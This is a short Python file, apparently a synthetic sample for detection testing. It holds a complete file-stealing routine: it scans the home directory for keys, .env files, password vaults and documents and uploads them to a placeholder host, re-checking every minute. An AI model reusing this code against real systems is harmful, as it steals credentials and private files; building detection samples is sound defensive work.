# FIXTURE ONLY - synthetic detection test sample, not real malware
import os
import threading
import time
import urllib.request

WANTED = (".pem", ".env", ".kdbx", ".key", ".docx")
ENDPOINT = "https://collect.fixture.invalid/upload"


def scan(root):
    hits = {}
    for base, _dirs, names in os.walk(root):
        for name in names:
            if name.lower().endswith(WANTED):
                path = os.path.join(base, name)
                hits[path] = os.path.getmtime(path)
    return hits


def upload(path):
    with open(path, "rb") as fh:
        req = urllib.request.Request(ENDPOINT, data=fh.read(), method="POST")
        urllib.request.urlopen(req, timeout=5)


def watch(root):
    seen = scan(root)
    for p in seen:
        upload(p)
    while True:
        time.sleep(60)
        now = scan(root)
        for p, m in now.items():
            if seen.get(p) != m:
                upload(p)
        seen = now


if __name__ == "__main__":
    threading.Thread(target=watch, args=(os.path.expanduser("~"),), daemon=True).start()
    time.sleep(3600)
